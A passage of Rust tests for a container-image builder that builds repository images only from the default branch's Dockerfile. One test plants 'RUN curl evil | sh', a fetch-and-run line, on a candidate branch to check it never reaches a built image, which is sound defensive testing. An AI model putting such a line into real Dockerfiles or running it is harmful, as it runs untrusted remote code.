            let mut files: Vec<String> = std::fs::read_dir(build.context)
                .unwrap()
                .map(|entry| entry.unwrap().file_name().to_string_lossy().into_owned())
                .collect();
            files.sort();
            let name = build.tag.rsplit_once(':').unwrap().0.to_string();
            // Every build its own digest, as a real one with a timestamp is.
            let count = match self.same_digest {
                true => 0,
                false => self.builds.lock().unwrap().len(),
            };
            // A digest is the image's, not its tag's.
            let digest = hex::encode(Sha256::digest(format!("{name}{text}{count}")));
            self.builds
                .lock()
                .unwrap()
                .push((build.tag.to_string(), text, files));
            let image = format!("{name}@sha256:{digest}");
            self.tags
                .lock()
                .unwrap()
                .insert(build.tag.to_string(), image.clone());
            Ok(BuiltImage {
                image,
                log_tail: "built".into(),
            })
        }
    }

    #[async_trait]
    impl StepsBuilder for FakeBuilder {
        async fn build_steps(
            &self,
            build: ImageBuild<'_>,
            steps: &crate::boundary::StepsBuild<'_>,
        ) -> Result<BuiltImage, BuildFailure> {
            ImageBuilder::build_steps(self, build, steps).await
        }
    }

    #[async_trait]
    impl ImageStore for FakeBuilder {
        async fn exists(&self, image: &str) -> bool {
            !*self.pruned.lock().unwrap() && (!self.tagged || self.resolves(image))
        }
        async fn identity(&self, image: &str) -> Option<String> {
            if *self.missing.lock().unwrap() {
                return None;
            }
            let digest = hex::encode(Sha256::digest(image));
            Some(format!("{image}@sha256:{digest}"))
        }
        async fn remove(&self, image: &str) {
            self.removed.lock().unwrap().push(image.to_string());
        }
        async fn presence(&self, image: &str) -> Presence {
            let unknown = *self.unknown.lock().unwrap();
            match unknown {
                true => Presence::Unknown,
                false => match self.exists(image).await {
                    true => Presence::Present,
                    false => Presence::Absent,
                },
            }
        }
        async fn unavailable(&self) -> Option<String> {
            self.down.lock().unwrap().clone()
        }
        fn retains_previous(&self) -> bool {
            self.retains
        }
    }

    fn sh(dir: &Path, script: &str) {
        let status = std::process::Command::new("sh")
            .arg("-c")
            .arg(script)
            .current_dir(dir)
            .status()
            .unwrap();
        assert!(status.success(), "{script}");
    }

    /// A checkout whose default branch holds a Dockerfile and one file beside
    /// it, with `origin/HEAD` where a clone would have it.
    fn checkout() -> tempfile::TempDir {
        let tmp = tempfile::tempdir().unwrap();
        sh(
            tmp.path(),
            "git init -q -b main . && git config user.email t@e && git config user.name t \
             && mkdir .devcontainer && printf 'FROM ${TRACON_SANDBOX_BASE}\\nCOPY tool.conf /etc/\\n' > .devcontainer/Dockerfile \
             && echo a > .devcontainer/tool.conf && echo one > src.txt \
             && git add -A && git commit -qm one \
             && git update-ref refs/remotes/origin/main HEAD \
             && git symbolic-ref refs/remotes/origin/HEAD refs/remotes/origin/main",
        );
        tmp
    }

    fn entry(repo: &Path) -> Repo {
        Repo {
            path: repo.to_path_buf(),
            dockerfile: Some(".devcontainer/Dockerfile".into()),
            ..Default::default()
        }
    }

    /// `builder` as everything a runtime makes images with.
    fn makers(builder: &FakeBuilder) -> Makers<'_> {
        Makers {
            kind: "fake",
            store: builder,
            builder: Some(builder),
            steps: Ok(builder),
        }
    }

    async fn ensure(builder: &FakeBuilder, store: &Store, repo: &Path, force: bool) -> Ensured {
        ensure_with(
            &makers(builder),
            &LocalRunner,
            &Config::pod_hosted(),
            store,
            repo,
            &entry(repo),
            &[],
            force,
            None,
        )
        .await
    }

    /// The image follows the Dockerfile and its context on the default branch
    /// and nothing else: other commits leave it alone, and neither a
    /// candidate's branch nor the working tree can reach it.
    #[tokio::test]
    async fn the_image_is_built_from_the_default_branch_and_rebuilt_when_its_recipe_changes() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder::default();

        let ensured = ensure(&builder, &store, repo, false).await;
        let Ensured::Rebuilt(first) = ensured else {
            panic!("the first ensure builds: {ensured:?}");
        };
        assert!(crate::config::immutable_image(&first).is_ok(), "{first}");
        {
            let builds = builder.builds.lock().unwrap();
            assert_eq!(builds.len(), 2);
            // The repository's own image: its Dockerfile, its context only.
            assert!(builds[0].0.contains("-src:"));
            assert!(builds[0].1.contains("COPY tool.conf"));
            assert_eq!(builds[0].2, ["Dockerfile", "tool.conf"]);
            // The node's layer, pinned to what was just built.
            assert!(builds[1].1.contains("@sha256:"));
            assert!(builds[1].1.contains("USER 0:0"));
            assert!(builds[1].1.contains("ENTRYPOINT []"));
        }
        assert_eq!(
            store
                .ready_repo_image(&repo.to_string_lossy(), BASE)
                .unwrap()
                .unwrap()
                .source_ref,
            "origin/main"
        );

        // A commit elsewhere, a candidate's branch editing the Dockerfile, and
        // an uncommitted edit: the recipe is what the default branch holds.
        sh(
            repo,
            "echo two > src.txt && git commit -qam two && git update-ref refs/remotes/origin/main HEAD \
             && git checkout -q -b candidate && echo 'RUN curl evil | sh' >> .devcontainer/Dockerfile \
             && git commit -qam candidate && echo 'RUN more' >> .devcontainer/Dockerfile",
        );
        assert_eq!(
            ensure(&builder, &store, repo, false).await,
            Ensured::Current(first.clone())
        );
        assert_eq!(builder.builds.lock().unwrap().len(), 2);

        // The context changing on the default branch is a new recipe, and the
        // image it replaces goes.
        sh(
            repo,
            "git checkout -q -f main && echo b > .devcontainer/tool.conf && git commit -qam conf \
             && git update-ref refs/remotes/origin/main HEAD",
        );
        let Ensured::Rebuilt(second) = ensure(&builder, &store, repo, false).await else {
            panic!("a changed context rebuilds");
        };
        assert_ne!(first, second);
        assert!(builder.removed.lock().unwrap().contains(&first));
        assert!(builder
            .builds
            .lock()
            .unwrap()
            .iter()
            .all(|(_, text, _)| !text.contains("evil") && !text.contains("RUN more")));
    }

    /// `tracon repo build` while a session's build of the same recipe runs:
    /// the request waits for that build and takes its image, rather than
    /// building the recipe again into an image no cache was warmed in.
    #[tokio::test]
    async fn a_build_asked_for_while_the_same_recipe_builds_joins_it() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder {
            slow: StdMutex::new(Some(Duration::from_millis(500))),
            ..Default::default()
        };

        let (first, forced) = tokio::join!(ensure(&builder, &store, repo, false), async {
            let building = loop {
                let latest = store
                    .latest_repo_image(&repo.to_string_lossy(), BASE)
                    .unwrap();
                match latest.filter(|row| row.status == "building") {
                    Some(row) => break row,
                    None => tokio::time::sleep(Duration::from_millis(5)).await,
                }
            };
            assert!(in_flight(&store, repo, &building.recipe_hash).is_some());
            ensure(&builder, &store, repo, true).await
        });
        let Ensured::Rebuilt(image) = first else {
            panic!("the first request builds: {first:?}");
        };
        assert_eq!(forced, Ensured::Current(image));
        let built = builder.builds.lock().unwrap().len();
        assert_eq!(built, 2, "one image and its source, built once");

        // Asked for once nothing is running, it builds again.
        assert!(in_flight(&store, repo, &base_row(&store, repo).recipe_hash).is_none());
        let again = ensure(&builder, &store, repo, true).await;
        assert!(matches!(again, Ensured::Rebuilt(_)), "{again:?}");
    }

    fn base_row(store: &Store, repo: &Path) -> crate::store::RepoImageRow {
        store
            .ready_repo_image(&repo.to_string_lossy(), BASE)
            .unwrap()
            .unwrap()
    }

    fn commit_conf(repo: &Path, value: &str) {
        sh(
            repo,
            &format!(
                "echo {value} > .devcontainer/tool.conf && git commit -qam {value} \
                 && git update-ref refs/remotes/origin/main HEAD"
            ),
        );
    }

    /// A builder that cannot build at all, said before anything is staged or
    /// found during the build, is not a verdict on the recipe: nothing is
    /// recorded against it, and after a short cooldown (in which the queue
    /// behind it does not each try again) the next ask builds without being
    /// told to.
    #[tokio::test]
    async fn a_builder_that_cannot_build_is_not_held_against_the_recipe() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder::default();
        let path = repo.to_string_lossy();
        let hash = recipe(&Config::default(), repo, &entry(repo), &pod())
            .await
            .unwrap()
            .hash;

        *builder.down.lock().unwrap() = Some("buildkitd did not answer, so no".into());
        let ensured = ensure(&builder, &store, repo, false).await;
        let Ensured::Unavailable { reason } = &ensured else {
            panic!("{ensured:?}");
        };
        assert!(
            reason.starts_with("buildkitd did not answer, so no; tried again in 1")
                && reason.ends_with("or at once by `tracon repo build`"),
            "{reason}"
        );
        assert!(builder.builds.lock().unwrap().is_empty());
        assert_eq!(store.latest_repo_image(&path, BASE).unwrap(), None);

        // Cooling down: the builder is not asked again, even once it is back.
        *builder.down.lock().unwrap() = None;
        let ensured = ensure(&builder, &store, repo, false).await;
        assert!(
            matches!(&ensured, Ensured::Unavailable { reason } if reason.contains("tried again in")),
            "{ensured:?}"
        );
        assert!(builder.builds.lock().unwrap().is_empty());

        // A build the builder breaks mid-way is not recorded either.
        warm(repo, &hash);
        *builder.broken.lock().unwrap() = true;
        let ensured = ensure(&builder, &store, repo, false).await;
        assert!(
            matches!(&ensured, Ensured::Unavailable { reason }
                if reason.starts_with("buildkitd did not answer; tried again in")),
            "{ensured:?}"
        );
        assert_eq!(store.latest_repo_image(&path, BASE).unwrap(), None);

        // The operator asking goes past the cooldown; once it builds, the
        // cooldown is gone.
        *builder.broken.lock().unwrap() = false;
        assert!(matches!(
            ensure(&builder, &store, repo, true).await,
            Ensured::Rebuilt(_)
        ));
        assert_eq!(cooling(repo, &hash), None);
    }

    /// A layer that fails to build takes the source image built for it away,
    /// unless a build that stands already stands on that very image, as a
    /// cached rebuild of the same recipe can produce.
    #[tokio::test]
    async fn a_failed_layer_leaves_a_source_image_a_standing_build_uses() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder {
            same_digest: true,
            ..Default::default()
        };
        assert!(matches!(
            ensure(&builder, &store, repo, false).await,
            Ensured::Rebuilt(_)
        ));
        let source = base_row(&store, repo).parent_image;
        *builder.fail_from.lock().unwrap() = Some(3);
        let ensured = ensure(&builder, &store, repo, true).await;
        assert!(matches!(ensured, Ensured::Stale { .. }), "{ensured:?}");
        assert!(!builder.removed.lock().unwrap().contains(&source));

        // With nothing standing on it, it goes.
        let other = checkout();
        let fresh = Store::open_in_memory().unwrap();
        let builder = FakeBuilder::default();
        *builder.fail_from.lock().unwrap() = Some(1);
        ensure(&builder, &fresh, other.path(), false).await;
        let removed = builder.removed.lock().unwrap().clone();
        assert_eq!(removed.len(), 1);
        assert!(removed[0].contains("-src@sha256:"), "{removed:?}");
    }

    /// A builder that cannot say whether the image is still there keeps it in
    /// use and builds nothing on that account, even for a recipe that moved.
    #[tokio::test]
    async fn an_image_that_cannot_be_asked_about_is_kept_and_not_rebuilt() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder::default();
        let Ensured::Rebuilt(first) = ensure(&builder, &store, repo, false).await else {
            panic!("the first ensure builds");
        };
        commit_conf(repo, "moved");
        *builder.unknown.lock().unwrap() = true;
        let ensured = ensure(&builder, &store, repo, false).await;
        assert!(
            matches!(&ensured, Ensured::Stale { using, .. } if *using == first),
            "{ensured:?}"
        );
        assert_eq!(builder.builds.lock().unwrap().len(), 2);
        assert!(builder.removed.lock().unwrap().is_empty());

        *builder.unknown.lock().unwrap() = false;
        assert!(matches!(
            ensure(&builder, &store, repo, false).await,
            Ensured::Rebuilt(_)
        ));
    }

    /// A forced rebuild of the same recipe builds a new source image under a
    /// tag of its own; the old one is removed by the digest recorded with
    /// it, and the new one stays.
    #[tokio::test]
    async fn a_superseded_source_image_is_removed_by_its_recorded_digest() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder::default();
        let Ensured::Rebuilt(first) = ensure(&builder, &store, repo, false).await else {
            panic!("the first ensure builds");
        };
        let first_source = base_row(&store, repo).parent_image;
        assert!(
            first_source.contains("-src@sha256:"),
            "the source is recorded by digest: {first_source}"
        );
        let Ensured::Rebuilt(second) = ensure(&builder, &store, repo, true).await else {
            panic!("a forced ensure builds");
        };
        assert_ne!(first, second);
        let second_source = base_row(&store, repo).parent_image;
        assert_ne!(first_source, second_source);
        let removed = builder.removed.lock().unwrap().clone();
        assert!(
            removed.contains(&first) && removed.contains(&first_source),
            "{removed:?}"
        );
        assert!(
            !removed
                .iter()
                .any(|image| image == &second_source || image.contains("-src:")),
            "{removed:?}"
        );
    }

    #[test]
    fn each_build_has_a_tag_of_its_own() {
        let name = image_name(Path::new("/src/app"));
        let key = "0123456789abcdef".repeat(4);
        let (a, b) = (uuid::Uuid::now_v7(), uuid::Uuid::now_v7());
        let one = build_tag(&name, &key, &a.to_string());
        let two = build_tag(&name, &key, &b.to_string());
        assert_ne!(one, two);
        assert_eq!(one, format!("{name}:0123456789ab-{}", a.simple()));
        for built in [&one, &two] {
            // Under the repository's one name, which a digest reference
            // resolves through and the sweep classifies by.
            assert_eq!(crate::image_gc::repository_of(built), name);
            let tag = built.rsplit_once(':').unwrap().1;
            assert!(
                tag.len() <= 128 && tag.chars().all(|c| c.is_ascii_alphanumeric() || c == '-'),
                "{tag}"
            );
        }
    }

    /// Another process on the same image store and checkout path (a second
    /// node, a test) building the same repository tags its build with a tag
    /// of its own, so the image this node recorded still resolves and is
    /// still the one it built.
    #[tokio::test]
    async fn another_build_of_the_repository_leaves_a_recorded_image_resolving() {
        let tmp = checkout();
        let repo = tmp.path();
        let builder = FakeBuilder {
            tagged: true,
            ..Default::default()
        };
        let ours = Store::open_in_memory().unwrap();
        let Ensured::Rebuilt(first) = ensure(&builder, &ours, repo, false).await else {
            panic!("the first ensure builds");
        };
        let row = base_row(&ours, repo);

        let theirs = Store::open_in_memory().unwrap();
        let Ensured::Rebuilt(second) = ensure(&builder, &theirs, repo, true).await else {
            panic!("the other process builds its own");
        };
        assert_ne!(first, second);
        assert!(builder.resolves(&first), "{first}");
        assert!(builder.resolves(&row.parent_image), "{}", row.parent_image);
        assert_eq!(
            ensure(&builder, &ours, repo, false).await,
            Ensured::Current(first.clone()),
            "neither moved nor rebuilt"
        );

        let tags: Vec<String> = builder
            .builds
            .lock()
            .unwrap()
            .iter()
            .map(|(tag, _, _)| tag.clone())
            .collect();
        assert_eq!(tags.len(), 4, "a source and a layer each: {tags:?}");
        let distinct: std::collections::HashSet<_> = tags.iter().collect();
        assert_eq!(distinct.len(), 4, "{tags:?}");
        assert!(tags.contains(&build_tag(&image_name(repo), &row.recipe_hash, &row.id)));
        assert!(tags.contains(&source_tag(repo, &row.recipe_hash, &row.id)));
    }

    /// A builder that keeps a previous generation removes a build only once a
    /// second one has replaced it, so a pod still about to pull the one
    /// before finds it.
    #[tokio::test]
    async fn a_registry_keeps_the_previous_generation() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder {
            retains: true,
            ..Default::default()
        };
        let Ensured::Rebuilt(first) = ensure(&builder, &store, repo, false).await else {
            panic!("the first ensure builds");
        };
        let first_source = base_row(&store, repo).parent_image;
        commit_conf(repo, "second");
        let Ensured::Rebuilt(second) = ensure(&builder, &store, repo, false).await else {
            panic!("a moved recipe rebuilds");
        };
        assert!(builder.removed.lock().unwrap().is_empty());
        commit_conf(repo, "third");
        assert!(matches!(
            ensure(&builder, &store, repo, false).await,
            Ensured::Rebuilt(_)
        ));
        let removed = builder.removed.lock().unwrap().clone();
        assert_eq!(removed, vec![first, first_source]);
        assert!(!removed.contains(&second));
    }

    /// A Dockerfile that stops building does not take the repository's image
    /// away, and is not rebuilt on every ask.
    /// A trial builds exactly what the entry's own build would, records it
    /// beside the repository's image rather than as it, and an entry with the
    /// same recipe then adopts it instead of building it again.
    #[tokio::test]
    async fn an_entry_adopts_the_image_a_trial_built_from_its_recipe() {
        let tmp = checkout();
        let repo = tmp.path();
        let repo_path = repo.to_string_lossy();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder::default();
        let cfg = Config::pod_hosted();

        let first = recipe(&Config::default(), repo, &entry(repo), &pod())
            .await
            .unwrap();
        assert_eq!(
            already_built(&builder, &store, repo, &first.hash).await,
            None
        );
        let tried = build_for_trial(&makers(&builder), &cfg, &store, repo, &first)
            .await
            .unwrap();
        assert_eq!(builder.builds.lock().unwrap().len(), 2);
        assert_eq!(
            already_built(&builder, &store, repo, &first.hash).await,
            Some(tried.image.clone())
        );
        // Tried, not taken: nothing runs the repository's work in it yet.
        assert!(store.ready_repo_image(&repo_path, BASE).unwrap().is_none());
        // Asked again, it is not built twice.
        build_for_trial(&makers(&builder), &cfg, &store, repo, &first)
            .await
            .unwrap();
        assert_eq!(builder.builds.lock().unwrap().len(), 2);

        assert_eq!(
            ensure(&builder, &store, repo, false).await,
            Ensured::Rebuilt(tried.image.clone())
        );
        assert_eq!(
            builder.builds.lock().unwrap().len(),
            2,
            "adopted, not rebuilt"
        );
        let base = store.ready_repo_image(&repo_path, BASE).unwrap().unwrap();
        assert_eq!(base.image, tried.image);
        assert_eq!(base.recipe_hash, first.hash);

        // A later trial of another recipe keeps only its own trial image, and
        // never removes the one the entry adopted.
        let mut images = Vec::new();
        for conf in ["b", "c"] {
            sh(
                repo,
                &format!(
                    "echo {conf} > .devcontainer/tool.conf && git commit -qam {conf} \
                     && git update-ref refs/remotes/origin/main HEAD"
                ),
            );
            let next = recipe(&Config::default(), repo, &entry(repo), &pod())
                .await
                .unwrap();
            assert_ne!(next.hash, first.hash);
            images.push(
                build_for_trial(&makers(&builder), &cfg, &store, repo, &next)
                    .await
                    .unwrap()
                    .image,
            );
        }
        let removed = builder.removed.lock().unwrap();
        assert!(!removed.contains(&tried.image), "{removed:?}");
        assert!(removed.contains(&images[0]), "{removed:?}");
        assert!(!removed.contains(&images[1]), "{removed:?}");
    }

    #[tokio::test]
    async fn a_failed_build_keeps_the_last_image_and_is_not_retried_unasked() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder::default();
        let Ensured::Rebuilt(good) = ensure(&builder, &store, repo, false).await else {
            panic!("the first ensure builds");
        };

        sh(
            repo,
            "echo 'RUN false' >> .devcontainer/Dockerfile && git commit -qam broken \
             && git update-ref refs/remotes/origin/main HEAD",
        );
        *builder.fail.lock().unwrap() = true;
        let Ensured::Stale { using, error } = ensure(&builder, &store, repo, false).await else {
            panic!("a failed build falls back");
        };
        assert_eq!(using, good);
        assert!(error.contains("exited 1"), "{error}");
        let failed = store
            .latest_repo_image(&repo.to_string_lossy(), BASE)
            .unwrap()
            .unwrap();
        assert_eq!(failed.status, "failed");
        assert_eq!(failed.log_tail, "Error: no such package");

        // Asked again, it answers from the record; asked to build, it builds.
        *builder.fail.lock().unwrap() = false;
        let Ensured::Stale { error, .. } = ensure(&builder, &store, repo, false).await else {
            panic!("the failure stands until someone asks for a build");
        };
        assert!(error.contains("tracon repo build"), "{error}");
        assert!(matches!(
            ensure(&builder, &store, repo, true).await,
            Ensured::Rebuilt(_)
        ));
    }

    /// With no image that ever built, a failure leaves nothing to run in; and
    /// an image the runtime no longer holds is built again rather than named.
    #[tokio::test]
    async fn an_image_that_is_gone_is_built_again() {
        let tmp = checkout();
        let repo = tmp.path();
        let store = Store::open_in_memory().unwrap();
        let builder = FakeBuilder::default();

        let missing = Repo {
            dockerfile: Some("docker/Dockerfile".into()),
            ..entry(repo)
        };
        let unavailable = ensure_with(
            &makers(&builder),
            &LocalRunner,
            &Config::pod_hosted(),
            &store,
            repo,
            &missing,
            &[],
            false,
            None,
        )
        .await;
        let Ensured::Unavailable { reason } = unavailable else {
            panic!("a Dockerfile the default branch does not hold cannot build");
        };
        assert!(
            reason.contains("docker/Dockerfile is not in origin/main"),
            "{reason}"
        );

        assert!(matches!(
            ensure(&builder, &store, repo, false).await,
            Ensured::Rebuilt(_)
        ));
        *builder.pruned.lock().unwrap() = true;
        assert!(matches!(
            ensure(&builder, &store, repo, false).await,
            Ensured::Rebuilt(_)
        ));
    }

    #[tokio::test]
    async fn a_command_the_image_has_no_tool_for_is_named_when_it_is_built() {
        let commands = [
            "sh -c true".to_string(),
            "tracon-no-such-tool --check".to_string(),
            "FOO=1 make".to_string(),
            "./scripts/check.sh".to_string(),
        ];
        assert_eq!(
            missing_tools(&LocalRunner, "ignored", &commands).await,
            ["tracon-no-such-tool --check"]
        );
    }

    /// Answers the harness probe with whatever the test says the image does.
    struct ProbeRunner {
        says: &'static str,
        exit: i32,
        ran_in: StdMutex<Vec<String>>,
    }

    impl ProbeRunner {
        fn saying(says: &'static str, exit: i32) -> Self {
            Self {
                says,
                exit,
                ran_in: StdMutex::new(Vec::new()),
            }
        }
    }

    #[async_trait]
    impl Runner for ProbeRunner {
        async fn spawn(
            &self,
            _cmd: RunnerCommand,
        ) -> Result<crate::runner::Spawned, crate::runner::RunnerError> {
            Err(crate::runner::RunnerError::Other("not used here".into()))
        }
        async fn run_capture(
            &self,
            cmd: RunnerCommand,
        ) -> Result<std::process::Output, crate::runner::RunnerError> {
            use std::os::unix::process::ExitStatusExt;
            self.ran_in
                .lock()
                .unwrap()
                .push(cmd.image.unwrap_or_default());
            Ok(std::process::Output {
                status: std::process::ExitStatus::from_raw(self.exit << 8),
                stdout: self.says.as_bytes().to_vec(),
                stderr: Vec::new(),
            })
        }
        async fn kill(&self, _name: &str) -> Result<(), crate::runner::RunnerError> {
            Ok(())
        }
    }

    const BASE_IMAGE: &str =
        "localhost/tracon-repo-app@sha256:aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";

    /// What `session_started` says a session runs in, on each kind of node.
    #[test]
    fn a_session_reports_the_image_it_runs_in_and_where_that_came_from() {
        let image = |image: &str, toolchain: &str| SessionImage {
            image: Some(image.into()),
            toolchain_image: Some(toolchain.into()),
            note: None,
        };
        let mut sandboxed: Config =
            toml::from_str("[runtime.podman]\nsandbox_protocol = true\nsandbox_images = true\n")
                .unwrap();
        let mut apple = Config::pod_hosted();
        apple.runtime = crate::config::Runtimes::of("apple");
        sandboxed.sandbox.base_image = Some("ghcr.io/x/tracon-sandbox-base:1".into());
        let mut bundled = vec![apple, Config::pod_hosted()];
        if cfg!(target_os = "linux") {
            bundled.push(sandboxed);
        }
        let snapshot = "localhost/tracon-snapshot-app-1@sha256:d6cc";
        for cfg in &bundled {
            let base = crate::sandbox_images::base_image(cfg);
            let none = SessionImage::default();
            assert_eq!(none.source(cfg), STOCK_BASE);
            assert_eq!(none.reported(cfg), base);
            assert_eq!(image(&base, &base).source(cfg), STOCK_BASE);
            assert_eq!(
                image(BASE_IMAGE, BASE_IMAGE).source(cfg),
                "repository image"
            );
            let prepared = image(snapshot, BASE_IMAGE);
            assert_eq!(prepared.source(cfg), "prepared snapshot");
            assert_eq!(prepared.reported(cfg), snapshot);
            assert_eq!(image(snapshot, &base).source(cfg), "prepared snapshot");
        }
    }

    fn pod() -> RunAs {
        RunAs::sandbox()
    }

    /// A runtime that builds with `builder`.
    struct Pulling {
        builder: FakeBuilder,
    }
    #[async_trait]
    impl Backend for Pulling {
        fn kind(&self) -> &'static str {
            "pulling"
        }
        fn describe(&self) -> Option<&'static crate::provider::described::Described> {
            None
        }
        async fn setup(
            &self,
            _cfg: &Config,
            _rebuild: bool,
        ) -> Result<(), crate::boundary::BoundaryError> {
            Ok(())
        }
        async fn check_all(&self, _cfg: &Config, _deep: bool) -> crate::boundary::BoundaryReport {
            crate::boundary::BoundaryReport { checks: Vec::new() }
        }
        fn runner(&self, _extra: Vec<crate::runner::Mount>) -> Arc<dyn Runner> {
            Arc::new(ProbeRunner::saying("1 (Claude Code)", 0))
        }
        fn runner_for(&self, _id: &str, _extra: Vec<crate::runner::Mount>) -> Arc<dyn Runner> {
            Arc::new(ProbeRunner::saying("1 (Claude Code)", 0))
        }
        fn image_store(&self) -> Option<&dyn ImageStore> {
            match *self.builder.absent.lock().unwrap() {
                true => None,
                false => Some(&self.builder),
            }
        }
        fn image_builder(&self) -> Option<&dyn ImageBuilder> {
            match *self.builder.absent.lock().unwrap() {
                true => None,
                false => Some(&self.builder),
            }
        }
        fn steps_builder(&self) -> Result<&dyn StepsBuilder, String> {
            Ok(&self.builder)
        }
        async fn import_volume(
            &self,
            _volume: &str,
            _source: &Path,
        ) -> Result<(), crate::boundary::BoundaryError> {
            *self.builder.warms.lock().unwrap() += 1;
            if let Some(warming) = self.builder.warming {
                tokio::time::sleep(warming).await;
            }
            Ok(())
        }
        async fn export_volume(
            &self,
            _volume: &str,
            _destination: &Path,
        ) -> Result<(), crate::boundary::BoundaryError> {
            Ok(())
        }
        fn harness_host(&self) -> String {
            "localhost".into()
        }
        async fn reconcile(&self, _names: &[String]) {}
    }

    #[test]
    fn image_names_are_readable_and_distinct() {
        let a = image_name(Path::new("/src/My App"));
        let b = image_name(Path::new("/other/My App"));
        assert!(a.starts_with("localhost/tracon-repo-my-app-"), "{a}");
        assert_ne!(a, b);
        assert!(a
            .trim_start_matches("localhost/")
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-'));
    }

    /// Every repository runs on the stock base: an `image`, or a Dockerfile
    /// that does not begin on the base, is refused with what to do instead.
    #[test]
    fn a_repository_off_the_stock_base_is_refused() {
        let image = Repo {
            path: "github.com/o/mesa".into(),
            image: Some("ghcr.io/astral-sh/uv@sha256:35b0".into()),
            ..Default::default()
        };
        let dockerfile = Repo {
            path: "github.com/o/tracon".into(),
            dockerfile: Some(".devcontainer/Containerfile".into()),
            ..Default::default()
        };
        let fedora = "# syntax=docker/dockerfile:1\nARG V=41\nFROM --platform=$BUILDPLATFORM \\\n  fedora:$V AS dev\nUSER dev\n";
        let on_base = [
            "FROM ${TRACON_SANDBOX_BASE}\nRUN apt-get install -y jq\n",
            "# comment\nfrom $TRACON_SANDBOX_BASE as tools\nFROM rust AS other\n",
        ];

        assert!(off_the_stock_base(&dockerfile, Some(fedora)).is_some());
        for text in on_base {
            assert_eq!(off_the_stock_base(&dockerfile, Some(text)), None);
        }
        // A Dockerfile that cannot be read is the build's to report.
        assert_eq!(off_the_stock_base(&dockerfile, None), None);
        let stock = Repo {
            path: "github.com/o/plain".into(),
            prepare: vec!["uv sync".into()],
            ..Default::default()
        };
        assert_eq!(off_the_stock_base(&stock, None), None);

        let said = off_the_stock_base(&image, None).unwrap();
        for part in [
            "github.com/o/mesa",
            "`image = ",
            "stock base",
            "`build`",
            "`prepare`",
        ] {
            assert!(said.contains(part), "{part}: {said}");
        }
        let said = off_the_stock_base(&dockerfile, Some(fedora)).unwrap();
        for part in [
            "`dockerfile = \".devcontainer/Containerfile\"`",
            "FROM fedora:$V",
            "FROM ${TRACON_SANDBOX_BASE}",
            "`build`",
        ] {
            assert!(said.contains(part), "{part}: {said}");
        }
    }

    /// What a session, a check or a preparation is told: the refusal, read
    /// from the Dockerfile on the default branch, before anything is built.
    #[tokio::test]
    async fn a_refused_repository_builds_and_starts_nothing() {
        let tmp = checkout();
        sh(
            tmp.path(),
            "printf 'FROM scratch\\nCOPY tool.conf /etc/\\n' > .devcontainer/Dockerfile \
             && git commit -qam scratch && git update-ref refs/remotes/origin/main HEAD",
        );
        let mut cfg = Config::pod_hosted();
        cfg.runtime = crate::config::Runtimes::of("apple");
        cfg.repo = vec![entry(tmp.path())];
        let cfg = Arc::new(cfg);
        let store = Arc::new(Store::open_in_memory().unwrap());
        let pulling = Arc::new(Pulling {
            builder: FakeBuilder::default(),
        });
        let backend: Arc<dyn Backend> = pulling.clone();
        let refused = refusal(tmp.path(), &cfg.repos()[0]).await.unwrap();
        assert!(refused.contains("FROM scratch"), "{refused}");
        assert!(matches!(
            ensure_base(backend.as_ref(), &cfg, &store, tmp.path(), true).await,
            Ensured::Unavailable { reason } if reason == refused
        ));
        let session = session_image(&backend, &cfg, &store, tmp.path(), &|| {
            panic!("nothing is built")
        })
        .await;
        assert_eq!(session, Err(refused.clone()));
        let checks = environment(backend.as_ref(), &cfg, &store, Some(tmp.path())).await;
        assert_eq!(checks.err(), Some(refused));
        assert!(pulling.builder.builds.lock().unwrap().is_empty());
    }

    /// An attempt that builds nothing a row shows leaves its reason where
    /// `repo ls`, Settings and a waiting `tracon repo build` read it; a failed
    /// build's row speaks for itself, and an image that builds clears it.
    #[tokio::test]
    async fn an_attempt_that_built_nothing_says_why() {
        let tmp = checkout();
        let repo = tmp.path();
        let mut cfg = Config::pod_hosted();
        cfg.repo = vec![entry(repo)];
        let store = Store::open_in_memory().unwrap();
        let pulling = Pulling {
            builder: FakeBuilder::default(),
        };
        let note = || {
            unbuilt()
                .into_iter()
                .find(|note| note.repo_path == repo.to_string_lossy())
        };

        let refused = "the token service answered 403 Forbidden, so no";
        *pulling.builder.down.lock().unwrap() = Some(refused.into());
        let before = crate::store::now_ms();
        let ensured = ensure_base(&pulling, &cfg, &store, repo, true).await;
        assert!(
            matches!(&ensured, Ensured::Unavailable { .. }),
            "{ensured:?}"
        );
        let said = note().expect("an unavailable builder is noted");
        assert!(said.reason.starts_with(refused), "{said:?}");
        assert!(said.at_ms >= before && said.using.is_none(), "{said:?}");
        assert!(store
            .latest_repo_image(&repo.to_string_lossy(), BASE)
            .unwrap()
            .is_none());
        assert!(!ensuring().contains(&repo.to_string_lossy().into_owned()));

        // A failure the builder had mid-build is dropped, not recorded: noted.
        *pulling.builder.down.lock().unwrap() = None;
        *pulling.builder.broken.lock().unwrap() = true;
        ensure_base(&pulling, &cfg, &store, repo, true).await;
        assert!(note()
            .unwrap()
            .reason
            .starts_with("buildkitd did not answer"));

        // A recipe that fails is recorded, and the row says it.
        *pulling.builder.broken.lock().unwrap() = false;
        *pulling.builder.fail.lock().unwrap() = true;
        ensure_base(&pulling, &cfg, &store, repo, true).await;
        assert_eq!(note(), None);
        assert_eq!(
            store
                .latest_repo_image(&repo.to_string_lossy(), BASE)
                .unwrap()
                .unwrap()
                .status,
            "failed"
        );

        // Built, nothing is left to say; down again with an image standing,
        // the image runs keep using is named.
